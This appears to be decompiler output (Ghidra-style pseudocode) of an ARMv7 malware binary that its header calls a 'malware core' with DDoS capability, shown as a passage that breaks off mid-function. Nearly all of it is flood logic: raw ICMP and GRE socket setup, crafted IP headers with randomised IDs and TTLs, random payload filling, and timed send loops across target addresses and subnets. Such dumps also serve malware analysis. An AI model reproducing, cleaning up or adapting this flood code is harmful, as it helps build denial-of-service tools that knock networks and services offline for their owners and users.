/*
 * STD000 v4 (ARMv7l) — Malware core, SplitMix32 obfuscator, ChaCha20-Poly1305 & HTTP/2 DDoS
 * Clean malware-only extraction (filtered out static libc/CRT boilerplate)
 * Functions: 82
 */

// ---------------------------------------------------------
// Function: entry @ 00011484
// ---------------------------------------------------------

/* WARNING: Control flow encountered bad instruction data */

void processEntry entry(void)

{
  FUN_000114fc();
                    /* WARNING: Bad instruction - Truncating control flow here */
  halt_baddata();
}

// ---------------------------------------------------------
// Function: FUN_000114fc @ 000114fc
// ---------------------------------------------------------

void FUN_000114fc(int *param_1,uint *param_2)

{
  int iVar1;
  uint *puVar2;
  int *piVar3;
  uint uVar4;
  uint *puVar5;
  int iVar6;
  uint auStack_108 [3];
  int *local_fc;
  int local_f8;
  int local_f4;
  int local_ec;
  uint auStack_88 [33];
  
  iVar1 = *param_1 + 2;
  do {
    piVar3 = param_1 + iVar1;
    iVar1 = iVar1 + 1;
  } while (*piVar3 != 0);
  puVar5 = (uint *)(param_1 + iVar1);
  iVar1 = 0;
  puVar2 = auStack_108;
  do {
    iVar1 = iVar1 + 1;
    *puVar2 = 0;
    puVar2 = puVar2 + 1;
  } while (iVar1 != 0x20);
  for (; uVar4 = *puVar5, uVar4 != 0; puVar5 = puVar5 + 2) {
    if (uVar4 < 0x20) {
      auStack_108[uVar4] = puVar5[1];
    }
  }
  iVar1 = 0;
  puVar2 = auStack_88;
  do {
    iVar1 = iVar1 + 1;
    *puVar2 = 0;
    puVar5 = param_2;
    puVar2 = puVar2 + 1;
  } while (iVar1 != 0x20);
  for (; uVar4 = *puVar5, uVar4 != 0; puVar5 = puVar5 + 2) {
    if (uVar4 < 0x20) {
      auStack_88[uVar4] = puVar5[1];
    }
  }
  iVar1 = local_f4;
  if (local_ec == 0) {
    while (local_ec = iVar1, local_ec != 0) {
      if (*local_fc == 2) {
        local_ec = (int)param_2 - local_fc[2];
        break;
      }
      local_fc = (int *)((int)local_fc + local_f8);
      iVar1 = local_ec + -1;
    }
  }
  iVar1 = local_ec + auStack_88[0x11] + auStack_88[0x12];
  while (piVar3 = (int *)(iVar1 - auStack_88[0x12]), auStack_88[0x12] != 0) {
    auStack_88[0x12] = auStack_88[0x12] + -8;
    if ((char)piVar3[1] == '\x17') {
      iVar6 = *piVar3;
      *(int *)(local_ec + iVar6) = *(int *)(local_ec + iVar6) + local_ec;
    }
  }
  iVar1 = local_ec + auStack_88[7] + auStack_88[8];
  while (piVar3 = (int *)(iVar1 - auStack_88[8]), auStack_88[8] != 0) {
    auStack_88[8] = auStack_88[8] + -0xc;
    if ((char)piVar3[1] == '\x17') {
      *(int *)(*piVar3 + local_ec) = piVar3[2] + local_ec;
    }
  }
                    /* WARNING: Could not recover jumptable at 0x000115d8. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  (**(code **)(DAT_0001167c + 0x115cc))(local_ec,param_1);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00011680 @ 00011680
// ---------------------------------------------------------

void FUN_00011680(void)

{
  code *UNRECOVERED_JUMPTABLE;
  
  if (DAT_000116b8 + 0x11694 == DAT_000116b4 + 0x11690) {
    return;
  }
  UNRECOVERED_JUMPTABLE = *(code **)(DAT_000116bc + 0x116a0 + DAT_000116c0);
  if (UNRECOVERED_JUMPTABLE == (code *)0x0) {
    return;
  }
                    /* WARNING: Could not recover jumptable at 0x000116b0. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  (*UNRECOVERED_JUMPTABLE)();
  return;
}

// ---------------------------------------------------------
// Function: _FINI_0 @ 00011714
// ---------------------------------------------------------

int _FINI_0(int param_1)

{
  int iVar1;
  int iVar2;
  
  iVar2 = DAT_00011788 + 0x11734;
  if (*(char *)(DAT_00011784 + 0x11724) != '\0') {
    return param_1;
  }
  if (*(int *)(iVar2 + DAT_0001178c) != 0) {
    param_1 = *(int *)(DAT_00011790 + 0x11750);
  }
  iVar1 = FUN_00011680(param_1);
  if (*(int *)(iVar2 + DAT_00011794) != 0) {
    iVar1 = DAT_00011798 + 0x11770;
  }
  *(undefined1 *)(DAT_0001179c + 0x11780) = 1;
  return iVar1;
}

// ---------------------------------------------------------
// Function: _INIT_0 @ 000117a0
// ---------------------------------------------------------

void _INIT_0(void)

{
  int iVar1;
  code *UNRECOVERED_JUMPTABLE;
  
  iVar1 = (DAT_00011708 + 0x116d8) - (DAT_00011704 + 0x116d4);
  if ((iVar1 >> 2) - (iVar1 >> 0x1f) >> 1 == 0) {
    return;
  }
  UNRECOVERED_JUMPTABLE = *(code **)(DAT_0001170c + 0x116f0 + DAT_00011710);
  if (UNRECOVERED_JUMPTABLE == (code *)0x0) {
    return;
  }
                    /* WARNING: Could not recover jumptable at 0x00011700. Too many branches */
                    /* WARNING: Treating indirect jump as call */
  (*UNRECOVERED_JUMPTABLE)();
  return;
}

// ---------------------------------------------------------
// Function: FUN_000117ec @ 000117ec
// ---------------------------------------------------------

void FUN_000117ec(undefined4 param_1,undefined4 param_2,undefined2 param_3,undefined4 param_4,
                 uint param_5,undefined4 param_6,ushort param_7,int param_8,int param_9,int param_10
                 ,int param_11)

{
  byte bVar1;
  undefined2 uVar2;
  short sVar3;
  undefined4 uVar4;
  int iVar5;
  undefined4 uVar6;
  uint uVar7;
  undefined4 local_38;
  undefined4 local_34;
  undefined4 local_30;
  undefined4 local_2c;
  
  *(undefined4 *)(param_9 + 0x10) = param_2;
  *(undefined4 *)(param_11 + 0x10) = param_2;
  uVar7 = (uint)param_7;
  uVar4 = FUN_000307cc(param_6);
  *(undefined4 *)(param_9 + 0xc) = uVar4;
  uVar4 = FUN_000307cc(param_6);
  *(undefined4 *)(param_11 + 0xc) = uVar4;
  uVar2 = FUN_00048e30();
  uVar2 = FUN_00046a70(uVar2);
  *(undefined2 *)(param_9 + 4) = uVar2;
  iVar5 = FUN_00048e30();
  bVar1 = (byte)iVar5 & 0x3f;
  if (iVar5 < 1) {
    bVar1 = -(-(byte)iVar5 & 0x3f);
  }
  *(byte *)(param_9 + 8) = bVar1 + 0x40;
  uVar2 = FUN_00048e30();
  uVar2 = FUN_00046a70(uVar2);
  *(undefined2 *)(param_11 + 4) = uVar2;
  iVar5 = FUN_00048e30();
  bVar1 = (byte)iVar5 & 0x3f;
  if (iVar5 < 1) {
    bVar1 = -(-(byte)iVar5 & 0x3f);
  }
  *(byte *)(param_11 + 8) = bVar1 + 0x40;
  if (uVar7 == 0) {
    iVar5 = FUN_00048e30();
    uVar7 = iVar5 + (((int)((ulonglong)((longlong)iVar5 * (longlong)DAT_00011acc) >> 0x20) + iVar5
                     >> 0xf) - (iVar5 >> 0x1f)) & 0xffff;
  }
  if (param_8 == 6) {
    if (param_5 < 0x44) {
      return;
    }
    uVar2 = FUN_00046a70(uVar7);
    *(undefined2 *)(param_11 + 0x14) = uVar2;
    uVar2 = FUN_00046a70(param_3);
    *(undefined2 *)(param_11 + 0x16) = uVar2;
    FUN_00048e30();
    uVar6 = FUN_00046a4c();
    uVar4 = DAT_00011ac4;
    *(undefined4 *)(param_11 + 0x1c) = 0;
    *(ushort *)(param_11 + 0x20) = *(ushort *)(param_11 + 0x20) & (ushort)uVar4 | 0x3f50;
    *(undefined4 *)(param_11 + 0x18) = uVar6;
    iVar5 = FUN_00048e30();
    uVar2 = FUN_00046a70(iVar5 + ((int)((longlong)iVar5 * (longlong)DAT_00011ac8 >> 0x2d) -
                                 (iVar5 >> 0x1f)) * -0xfbff + 0x400U & 0xffff);
    *(undefined4 *)(param_11 + 0x24) = 0;
    *(undefined2 *)(param_11 + 0x22) = uVar2;
    iVar5 = FUN_00048128(*(undefined2 *)(param_11 + 2));
    uVar2 = FUN_0001b19c(param_11 + 0x14,iVar5 + -0x14,*(undefined4 *)(param_11 + 0xc),
                         *(undefined4 *)(param_11 + 0x10),6);
    *(undefined2 *)(param_11 + 0x24) = uVar2;
  }
  else if (param_8 == 0x11) {
    if (param_5 < 0x38) {
      return;
    }
    uVar2 = FUN_00046a70(uVar7);
    *(undefined2 *)(param_11 + 0x14) = uVar2;
    uVar2 = FUN_00046a70(param_3);
    *(undefined2 *)(param_11 + 0x16) = uVar2;
    sVar3 = FUN_00048128(*(undefined2 *)(param_11 + 2));
    uVar2 = FUN_00046a70(sVar3 + -0x14);
    *(undefined2 *)(param_11 + 0x1a) = 0;
    *(undefined2 *)(param_11 + 0x18) = uVar2;
    iVar5 = FUN_00048128(*(undefined2 *)(param_11 + 2));
    uVar2 = FUN_0001b19c(param_11 + 0x14,iVar5 + -0x14,*(undefined4 *)(param_11 + 0xc),
                         *(undefined4 *)(param_11 + 0x10),0x11);
    *(undefined2 *)(param_11 + 0x1a) = uVar2;
  }
  *(undefined2 *)(param_11 + 10) = 0;
  uVar2 = FUN_0001b12c(param_11,0x14);
  *(undefined2 *)(param_11 + 10) = uVar2;
  *(undefined2 *)(param_10 + 4) = 0;
  *(undefined2 *)(param_10 + 6) = 0;
  uVar2 = FUN_0001b12c(param_10,param_5 - 0x14);
  *(undefined2 *)(param_10 + 4) = uVar2;
  *(undefined2 *)(param_9 + 10) = 0;
  uVar2 = FUN_0001b12c(param_9,0x14);
  local_38 = 2;
  local_30 = 0;
  local_2c = 0;
  *(undefined2 *)(param_9 + 10) = uVar2;
  local_34 = param_2;
  uVar2 = FUN_00046a70(param_3);
  local_38 = CONCAT22(uVar2,(undefined2)local_38);
  FUN_00048c28(param_1,param_4,param_5,0,&local_38,0x10);
  return;
}

// ---------------------------------------------------------
// Function: FUN_00011ad0 @ 00011ad0
// ---------------------------------------------------------

undefined4 FUN_00011ad0(undefined4 *param_1)

{
  undefined1 uVar1;
  undefined2 uVar2;
  int iVar3;
  int iVar4;
  undefined4 uVar5;
  int iVar6;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int extraout_r1_02;
  int extraout_r1_03;
  int extraout_r1_04;
  int iVar7;
  int iVar8;
  uint uVar9;
  byte bVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  uint uVar14;
  undefined1 *puVar15;
  int iVar16;
  uint uVar17;
  int iVar18;
  undefined1 *puVar19;
  uint uVar20;
  uint uVar21;
  uint uVar22;
  undefined4 *puVar23;
  undefined4 *puVar24;
  short sVar25;
  bool bVar26;
  longlong lVar27;
  undefined8 uVar28;
  uint local_6b8;
  uint local_6b4;
  uint local_6b0;
  uint local_6a0;
  uint local_69c;
  uint local_694;
  undefined4 local_684;
  undefined4 local_680;
  undefined4 local_67c;
  undefined4 uStack_678;
  undefined4 uStack_674;
  undefined1 local_670 [2];
  undefined2 local_66e;
  undefined2 local_66c;
  char local_668;
  undefined1 local_667;
  undefined2 local_666;
  undefined4 local_664;
  undefined4 local_660;
  undefined1 local_65c [2];
  undefined2 local_65a;
  undefined2 local_658;
  undefined2 local_656;
  undefined1 auStack_654 [1576];
  
  if ((param_1 != (undefined4 *)0x0) && (iVar3 = FUN_00048d70(2,3,1), -1 < iVar3)) {
    local_684 = 1;
    iVar4 = FUN_00048c60(iVar3,0,3,&local_684,4);
    if (-1 < iVar4) {
      local_6b4 = (uint)*(ushort *)(param_1 + 6);
      if ((local_6b4 == 0) && (local_6b4 = (uint)*(ushort *)((int)param_1 + 0x16), local_6b4 == 0))
      {
        local_6b4 = 0x38;
      }
      else if ((int)DAT_00012848 <= (int)local_6b4) {
        local_6b4 = DAT_00012848;
      }
      local_6a0 = (uint)*(ushort *)((int)param_1 + 0x1a);
      if (local_6a0 == 0) {
        local_69c = local_6b4;
        local_6a0 = local_6b4;
      }
      else {
        if ((int)DAT_00012848 <= (int)local_6a0) {
          local_6a0 = DAT_00012848;
        }
        local_69c = local_6a0;
        if ((int)local_6a0 <= (int)local_6b4) {
          local_69c = local_6b4;
        }
      }
      FUN_0004acb0(local_670,0,0x640);
      local_660 = param_1[1];
      local_670[0] = 0x45;
      local_667 = 1;
      local_65c[0] = 8;
      local_658 = FUN_00046a70(DAT_0001284c);
      uVar21 = param_1[0x440];
      uVar11 = param_1[0x441] & ~((int)param_1[0x441] >> 0x1f);
      local_656 = 0;
      local_65a = 0;
      lVar27 = FUN_0004d7e4();
      iVar4 = DAT_00012850;
      iVar7 = param_1[0x43e];
      uVar12 = (uint)(lVar27 + (ulonglong)(uint)param_1[4]);
      iVar13 = (int)(lVar27 + (ulonglong)(uint)param_1[4] >> 0x20);
      iVar8 = iVar7;
      if (iVar7 < 1) {
        iVar8 = 1;
      }
      uVar9 = uVar21 & ~((int)uVar21 >> 0x1f);
      if (*(char *)(param_1 + 10) == '\0') {
        if (*(char *)(param_1 + 5) != '\0') {
          puVar19 = (undefined1 *)(DAT_00012850 + 0x12217);
          sVar25 = 0;
          do {
            uVar28 = FUN_0004d7e4(0);
            iVar6 = (int)((ulonglong)uVar28 >> 0x20);
            bVar26 = (uint)uVar28 < uVar12;
            if ((int)(iVar6 - (iVar13 + (uint)bVar26)) < 0 ==
                (SBORROW4(iVar6,iVar13) != SBORROW4(iVar6 - iVar13,(uint)bVar26))) break;
            uVar20 = local_6b4;
            if ((int)local_6b4 < (int)local_6a0) {
              uVar5 = FUN_00048e30();
              FUN_00042624(uVar5,(1 - local_6b4) + local_69c);
              uVar20 = extraout_r1 + local_6b4;
            }
            uVar17 = DAT_00012860;
            uVar22 = param_1[0x40b];
            if ((int)uVar22 < 1) {
              if ((int)DAT_00012848 <= (int)uVar20) {
                uVar20 = DAT_00012848;
              }
              if (*(int *)(DAT_00012854 + 0x11cb0) == 0) {
                puVar15 = (undefined1 *)(iVar4 + 0x11c3b);
                do {
                  uVar1 = FUN_00048e30();
                  puVar15 = puVar15 + 1;
                  *puVar15 = uVar1;
                } while (puVar19 != puVar15);
                *(undefined4 *)(DAT_00012858 + 0x11cec) = 1;
              }
              FUN_0004a5cc(auStack_654,DAT_0001285c + 0x11cfc,uVar20);
            }
            else {
              if ((int)DAT_00012860 <= (int)uVar22) {
                uVar22 = DAT_00012860;
              }
              FUN_0004a5cc(auStack_654,(int)param_1 + 0x29,uVar22);
              uVar20 = uVar22;
              if ((param_1[7] != 0) &&
                 (uVar14 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar22 < (int)uVar14)) {
                uVar20 = uVar14;
                if ((int)uVar17 <= (int)uVar14) {
                  uVar20 = uVar17;
                }
                if (param_1[0x42d] == 0) {
                  if ((int)uVar22 < (int)uVar20) {
                    puVar15 = local_670 + uVar22 + 0x1b;
                    iVar6 = 0;
                    do {
                      FUN_00042624(iVar6,uVar22);
                      iVar6 = iVar6 + 1;
                      puVar15 = puVar15 + 1;
                      *puVar15 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_03);
                    } while (uVar20 - uVar22 != iVar6);
                  }
                }
                else if ((int)uVar22 < (int)uVar20) {
                  puVar15 = local_670 + uVar22 + 0x1b;
                  do {
                    uVar1 = FUN_00048e30();
                    puVar15 = puVar15 + 1;
                    *puVar15 = uVar1;
                  } while (puVar15 != auStack_654 + (uVar20 - 1));
                }
              }
            }
            uVar2 = FUN_00048e30();
            iVar16 = 0;
            local_66c = FUN_00046a70(uVar2);
            iVar6 = FUN_00048e30();
            bVar10 = (byte)iVar6 & 0x3f;
            if (iVar6 < 1) {
              bVar10 = -(-(byte)iVar6 & 0x3f);
            }
            local_668 = bVar10 + 0x40;
            local_66e = FUN_00046a70(uVar20 + 0x1c & 0xffff);
            do {
              if (iVar7 < 2) {
                local_67c = param_1[1];
              }
              else {
                local_67c = param_1[iVar16 + 0x42e];
              }
              local_680 = *param_1;
              uStack_678 = param_1[2];
              uStack_674 = param_1[3];
              local_660 = local_67c;
              local_664 = FUN_000307cc(param_1 + 0x442);
              local_656 = FUN_00046a70(sVar25);
              local_65a = 0;
              local_65a = FUN_0001b12c(local_65c,uVar20 + 8);
              local_666 = 0;
              local_666 = FUN_0001b12c(local_670,0x14);
              iVar6 = FUN_00048c28(iVar3,local_670,uVar20 + 0x1c,0,&local_680,0x10);
              if (0 < iVar6) {
                sVar25 = sVar25 + 1;
              }
              if (0 < (int)uVar21) {
                uVar17 = uVar9;
                if ((int)uVar9 < (int)uVar11) {
                  uVar5 = FUN_00048e30(iVar6);
                  FUN_00042624(uVar5,(uVar11 + 1) - uVar9);
                  uVar17 = extraout_r1_00 + uVar9;
                }
                FUN_0004db14(uVar17);
              }
              iVar16 = iVar16 + 1;
            } while (iVar8 != iVar16);
          } while (*(char *)(param_1 + 5) != '\0');
        }
      }
      else {
        local_6b8 = FUN_00048104(param_1[9]);
        iVar4 = DAT_00012864;
        local_694 = local_6b8;
        if (*(char *)(param_1 + 10) != ' ') {
          uVar20 = -1 << (uint)(byte)(0x20 - *(char *)(param_1 + 10));
          local_694 = local_6b8 & uVar20;
          local_6b8 = ~uVar20 | local_6b8;
        }
        local_680 = *param_1;
        local_67c = param_1[1];
        uStack_678 = param_1[2];
        uStack_674 = param_1[3];
        if (*(char *)(param_1 + 5) != '\0') {
          puVar19 = (undefined1 *)(DAT_00012864 + 0x125a3);
          sVar25 = 0;
          do {
            while( true ) {
              uVar28 = FUN_0004d7e4(0);
              iVar6 = (int)((ulonglong)uVar28 >> 0x20);
              bVar26 = (uint)uVar28 < uVar12;
              if ((int)(iVar6 - (iVar13 + (uint)bVar26)) < 0 ==
                  (SBORROW4(iVar6,iVar13) != SBORROW4(iVar6 - iVar13,(uint)bVar26)))
              goto LAB_00011e74;
              uVar20 = local_6b4;
              if ((int)local_6b4 < (int)local_6a0) {
                uVar5 = FUN_00048e30();
                FUN_00042624(uVar5,(1 - local_6b4) + local_69c);
                uVar20 = extraout_r1_01 + local_6b4;
              }
              uVar17 = DAT_00012860;
              uVar22 = param_1[0x40b];
              if ((int)uVar22 < 1) {
                local_6b0 = DAT_00012848;
                if ((int)uVar20 < (int)DAT_00012848) {
                  local_6b0 = uVar20;
                }
                if (*(int *)(DAT_00012868 + 0x1204c) == 0) {
                  puVar15 = (undefined1 *)(iVar4 + 0x11fc7);
                  do {
                    uVar1 = FUN_00048e30();
                    puVar15 = puVar15 + 1;
                    *puVar15 = uVar1;
                  } while (puVar19 != puVar15);
                  *(undefined4 *)(DAT_0001286c + 0x1208c) = 1;
                }
                FUN_0004a5cc(auStack_654,DAT_00012870 + 0x1209c,local_6b0);
              }
              else {
                if ((int)DAT_00012860 <= (int)uVar22) {
                  uVar22 = DAT_00012860;
                }
                FUN_0004a5cc(auStack_654,(int)param_1 + 0x29,uVar22);
                local_6b0 = uVar22;
                if ((param_1[7] != 0) &&
                   (uVar20 = (uint)*(ushort *)((int)param_1 + 0x16), (int)uVar22 < (int)uVar20)) {
                  local_6b0 = uVar17;
                  if ((int)uVar20 < (int)uVar17) {
                    local_6b0 = uVar20;
                  }
                  if (param_1[0x42d] == 0) {
                    if ((int)uVar22 < (int)local_6b0) {
                      puVar15 = local_670 + uVar22 + 0x1b;
                      iVar6 = 0;
                      do {
                        FUN_00042624(iVar6,uVar22);
                        iVar6 = iVar6 + 1;
                        puVar15 = puVar15 + 1;
                        *puVar15 = *(undefined1 *)((int)param_1 + 0x29 + extraout_r1_02);
                      } while (local_6b0 - uVar22 != iVar6);
                    }
                  }
                  else if ((int)uVar22 < (int)local_6b0) {
                    puVar15 = local_670 + uVar22 + 0x1b;
                    do {
                      uVar1 = FUN_00048e30();
                      puVar15 = puVar15 + 1;
                      *puVar15 = uVar1;
                    } while (auStack_654 + (local_6b0 - 1) != puVar15);
                  }
                }
              }
              uVar20 = local_6b0 + 0x1c;
              local_66e = FUN_00046a70(uVar20 & 0xffff);
              if (*(char *)(param_1 + 10) == ' ') break;
              if (*(char *)(param_1 + 10) == '\x1f') {
                iVar16 = local_6b0 + 8;
                local_67c = FUN_00046a4c(local_694);
                puVar23 = param_1 + 0x442;
                local_660 = local_67c;
                local_664 = FUN_000307cc(puVar23);
                uVar2 = FUN_00048e30();
                local_66c = FUN_00046a70(uVar2);
                iVar6 = FUN_00048e30();
                bVar10 = (byte)iVar6 & 0x3f;
                if (iVar6 < 1) {
                  bVar10 = -(-(byte)iVar6 & 0x3f);
                }
                local_668 = bVar10 + 0x40;
                local_656 = FUN_00046a70(sVar25);
                local_65a = 0;
                local_65a = FUN_0001b12c(local_65c,iVar16);
                local_666 = 0;
                local_666 = FUN_0001b12c(local_670,0x14);
                iVar6 = FUN_00048c28(iVar3,local_670,uVar20,0,&local_680,0x10);
                if (0 < iVar6) {
                  sVar25 = sVar25 + 1;
                }
                local_67c = FUN_00046a4c(local_6b8);
                local_660 = local_67c;
                local_664 = FUN_000307cc(puVar23);
                uVar2 = FUN_00048e30();
                local_66c = FUN_00046a70(uVar2);
                iVar6 = FUN_00048e30();
                bVar10 = (byte)iVar6 & 0x3f;
                if (iVar6 < 1) {
                  bVar10 = -(-(byte)iVar6 & 0x3f);
                }
                local_668 = bVar10 + 0x40;
                local_656 = FUN_00046a70(sVar25);
                local_65a = 0;
                local_65a = FUN_0001b12c(local_65c,iVar16);
                local_666 = 0;
                local_666 = FUN_0001b12c(local_670,0x14);
                iVar6 = FUN_00048c28(iVar3,local_670,uVar20,0,&local_680,0x10);
                if (0 < iVar6) {
                  sVar25 = sVar25 + 1;
                }
                if (1 < iVar7) {
                  iVar18 = 1;
                  puVar24 = param_1 + 0x42e;
                  do {
                    puVar24 = puVar24 + 1;
                    local_67c = *puVar24;
                    local_660 = local_67c;
                    local_664 = FUN_000307cc(puVar23);
                    iVar18 = iVar18 + 1;
                    uVar2 = FUN_00048e30();
                    local_66c = FUN_00046a70(uVar2);
                    iVar6 = FUN_00048e30();
                    bVar10 = (byte)iVar6 & 0x3f;
                    if (iVar6 < 1) {
                      bVar10 = -(-(byte)iVar6 & 0x3f);
                    }
                    local_668 = bVar10 + 0x40;
                    local_656 = FUN_00046a70(sVar25);
                    local_65a = 0;
                    local_65a = FUN_0001b12c(local_65c,iVar16);
                    local_666 = 0;
                    local_666 = FUN_0001b12c(local_670,0x14);
                    iVar6 = FUN_00048c28(iVar3,local_670,uVar20,0,&local_680,0x10);
                    if (0 < iVar6) {
                      sVar25 = sVar25 + 1;
                    }
                  } while (iVar18 < iVar8);
                }
                goto LAB_000125dc;
              }
              if (local_694 + 1 < local_6b8) {
                uVar17 = local_694 + 1;
                do {
                  local_67c = FUN_00046a4c(uVar17);
                  uVar17 = uVar17 + 1;
                  local_660 = local_67c;
                  local_664 = FUN_000307cc(param_1 + 0x442);
                  uVar2 = FUN_00048e30();
                  local_66c = FUN_00046a70(uVar2);
                  iVar6 = FUN_00048e30();
                  bVar10 = (byte)iVar6 & 0x3f;
                  if (iVar6 < 1) {
                    bVar10 = -(-(byte)iVar6 & 0x3f);
                  }
                  local_668 = bVar10 + 0x40;
                  local_656 = FUN_00046a70(sVar25);
                  local_65a = 0;
                  local_65a = FUN_0001b12c(local_65c,local_6b0 + 8);
                  local_666 = 0;
                  local_666 = FUN_0001b12c(local_670,0x14);
                  iVar6 = FUN_00048c28(iVar3,local_670,uVar20,0,&local_680,0x10);
                  if (0 < iVar6) {
                    sVar25 = sVar25 + 1;
                  }
                } while (uVar17 < local_6b8);
              }
              if (1 < iVar7) {
                iVar6 = 1;
                puVar23 = param_1 + 0x42e;
                do {
                  puVar23 = puVar23 + 1;
                  local_67c = *puVar23;
                  local_660 = local_67c;
                  local_664 = FUN_000307cc(param_1 + 0x442);
                  iVar6 = iVar6 + 1;
                  uVar2 = FUN_00048e30();
                  local_66c = FUN_00046a70(uVar2);
                  iVar16 = FUN_00048e30();
                  bVar10 = (byte)iVar16 & 0x3f;
                  if (iVar16 < 1) {
                    bVar10 = -(-(byte)iVar16 & 0x3f);
                  }
                  local_668 = bVar10 + 0x40;
                  local_656 = FUN_00046a70(sVar25);
                  local_65a = 0;
                  local_65a = FUN_0001b12c(local_65c,local_6b0 + 8);
                  local_666 = 0;
                  local_666 = FUN_0001b12c(local_670,0x14);
                  iVar16 = FUN_00048c28(iVar3,local_670,uVar20,0,&local_680,0x10);
                  if (0 < iVar16) {
                    sVar25 = sVar25 + 1;
                  }
                } while (iVar6 < iVar8);
              }
LAB_000122b4:
              if (*(char *)(param_1 + 5) == '\0') goto LAB_00011e74;
            }
            local_67c = FUN_00046a4c(local_694);
            local_660 = local_67c;
            local_664 = FUN_000307cc(param_1 + 0x442);
            uVar2 = FUN_00048e30();
            local_66c = FUN_00046a70(uVar2);
            iVar6 = FUN_00048e30();
            bVar10 = (byte)iVar6 & 0x3f;
            if (iVar6 < 1) {
              bVar10 = -(-(byte)iVar6 & 0x3f);
            }
            local_668 = bVar10 + 0x40;
            local_656 = FUN_00046a70(sVar25);
            local_65a = 0;
            local_65a = FUN_0001b12c(local_65c,local_6b0 + 8);
            local_666 = 0;
            local_666 = FUN_0001b12c(local_670,0x14);
            iVar6 = FUN_00048c28(iVar3,local_670,uVar20,0,&local_680,0x10);
            if (0 < iVar6) {
              sVar25 = sVar25 + 1;
            }
            if (1 < iVar7) {
              iVar16 = 1;
              puVar23 = param_1 + 0x42e;
              do {
                puVar23 = puVar23 + 1;
                local_67c = *puVar23;
                local_660 = local_67c;
                local_664 = FUN_000307cc(param_1 + 0x442);
                iVar16 = iVar16 + 1;
                uVar2 = FUN_00048e30();
                local_66c = FUN_00046a70(uVar2);
                iVar6 = FUN_00048e30();
                bVar10 = (byte)iVar6 & 0x3f;
                if (iVar6 < 1) {
                  bVar10 = -(-(byte)iVar6 & 0x3f);
                }
                local_668 = bVar10 + 0x40;
                local_656 = FUN_00046a70(sVar25);
                local_65a = 0;
                local_65a = FUN_0001b12c(local_65c,local_6b0 + 8);
                local_666 = 0;
                local_666 = FUN_0001b12c(local_670,0x14);
                iVar6 = FUN_00048c28(iVar3,local_670,uVar20,0,&local_680,0x10);
                if (0 < iVar6) {
                  sVar25 = sVar25 + 1;
                }
              } while (iVar16 < iVar8);
            }
LAB_000125dc:
            if ((int)uVar21 < 1) goto LAB_000122b4;
            uVar20 = uVar9;
            if ((int)uVar9 < (int)uVar11) {
              uVar5 = FUN_00048e30(iVar6);
              FUN_00042624(uVar5,(uVar11 + 1) - uVar9);
              uVar20 = extraout_r1_04 + uVar9;
            }
            FUN_0004db14(uVar20);
          } while (*(char *)(param_1 + 5) != '\0');
        }
      }
    }
LAB_00011e74:
    FUN_0004d814(iVar3);
  }
  return 0;
}

// ---------------------------------------------------------
// Function: FUN_00012874 @ 00012874
// ---------------------------------------------------------

undefined4 FUN_00012874(int param_1)

{
  undefined1 uVar1;
  uint uVar2;
  int iVar3;
  uint uVar4;
  undefined4 uVar5;
  uint uVar6;
  int iVar7;
  int extraout_r1;
  int extraout_r1_00;
  int extraout_r1_01;
  int iVar8;
  uint uVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  int iVar13;
  uint uVar14;
  uint uVar15;
  char cVar16;
  uint uVar17;
  uint uVar18;
  uint uVar19;
  int iVar20;
  undefined4 *puVar21;
  uint uVar22;
  undefined1 *puVar23;
  bool bVar24;
  longlong lVar25;
  undefined8 uVar26;
  undefined4 local_20f8;
  int local_20f0;
  uint local_20e0;
  undefined4 local_20ac;
  undefined2 local_20a8 [4];
  undefined1 local_209f;
  undefined2 local_2094;
  undefined2 local_2092;
  undefined2 local_208c;
  undefined2 local_208a;
  undefined2 local_2086;
  char local_2083;
  undefined1 auStack_2079 [8277];
  
  if (param_1 != 0) {
    if (*(short *)(param_1 + 0x2a) == 1) {
      cVar16 = '\x06';
      local_20f8 = 6;
    }
    else if (*(short *)(param_1 + 0x2a) == 2) {
      cVar16 = '\x11';
      local_20f8 = 0x11;
    }
    else {
      cVar16 = '\0';
      local_20f8 = 0;
    }
    uVar2 = FUN_00048d70(2,3,0x2f);
    if (-1 < (int)uVar2) {
      local_20ac = 1;
      iVar3 = FUN_00048c60(uVar2,0,3,&local_20ac,4);
      if (-1 < iVar3) {
        if (cVar16 == '\x06') {
          local_20e0 = 0x44;
        }
        else if (cVar16 == '\x11') {
          local_20e0 = 0x38;
        }
        else {
          local_20e0 = 0x30;
        }
        uVar10 = *(uint *)(param_1 + 0x1c);
        if ((uVar10 == 0) && (uVar10 = *(uint *)(param_1 + 0x18), uVar10 == 0)) {
          uVar11 = *(uint *)(param_1 + 0x20);
        }
        else {
          if ((int)uVar10 <= (int)local_20e0) {
            uVar10 = local_20e0;
          }
          if (0x1fff < (int)uVar10) {
            uVar10 = 0x2000;
          }
          uVar11 = *(uint *)(param_1 + 0x20);
          local_20e0 = uVar10;
        }
        uVar10 = local_20e0;
        if ((uVar11 != 0) && (uVar10 = uVar11, (int)uVar11 < (int)local_20e0)) {
          uVar10 = local_20e0;
        }
        if (0x1fff < (int)uVar10) {
          uVar10 = 0x2000;
        }
        local_209f = 0x2f;
        local_20a8[3] = 0;
        uVar11 = uVar10;
        if ((int)uVar10 < (int)local_20e0) {
          uVar11 = local_20e0;
        }
        local_20a8[0] = 0x45;
        local_2094 = FUN_00046a70(0x8000);
        local_2092 = FUN_00046a70(0x800);
        local_2086 = 0;
        uVar12 = *(uint *)(param_1 + 0x10c8) & ~((int)*(uint *)(param_1 + 0x10c8) >> 0x1f);
        local_208c = 0x45;
        uVar19 = *(uint *)(param_1 + 0x10c4);
        local_2083 = cVar16;
        lVar25 = FUN_0004d7e4(0);
        lVar25 = lVar25 + (ulonglong)*(uint *)(param_1 + 0x10);
        iVar13 = (int)((ulonglong)lVar25 >> 0x20);
        iVar7 = *(int *)(param_1 + 0x11b0);
        uVar4 = (uint)*(ushort *)(param_1 + 0x2c);
        iVar3 = iVar7;
        if (iVar7 < 1) {
          iVar3 = 1;
        }
        uVar14 = *(uint *)(param_1 + 0x11b4);
        if ((int)*(uint *)(param_1 + 0x11b4) <= (int)uVar4) {
          uVar14 = uVar4;
        }
        uVar15 = uVar19 & ~((int)uVar19 >> 0x1f);
        if (*(char *)(param_1 + 0x14) != '\0') {
          do {
